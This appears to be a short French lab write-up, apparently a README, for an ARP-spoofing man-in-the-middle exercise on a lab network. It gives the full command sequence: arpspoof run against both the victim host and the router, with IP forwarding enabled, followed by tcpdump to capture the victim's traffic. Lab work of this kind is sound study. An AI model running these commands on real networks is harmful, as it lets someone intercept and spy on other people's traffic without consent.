#Sur IT-01 et RED-01

`arp -n`

#Sur RT-01

`show ip arp`

#Sur RED-01
Activer le forwarding IPv4 = pour relayer vers la bonne interface (MITM)

#Terminal 1 (empoisonner IT-01)

`sudo arpspoof -i ens3 -t 10.1.0.1 10.1.0.254`

#Terminal 2 (empoisonner le routeur RT-01)

`sudo arpspoof -i ens3 -t 10.1.0.254 10.1.0.1### `

<img width="491" height="78" alt="image" src="https://github.com/user-attachments/assets/6cd47587-cd82-41ee-a69c-295a45511942" />
<img width="794" height="151" alt="image" src="https://github.com/user-attachments/assets/02aa9382-d88a-435b-8348-e005ccbfe6c3" />


#Sniffer le trafic / espionner

`sudo tcpdump -i ens3 host 10.1.0.1`
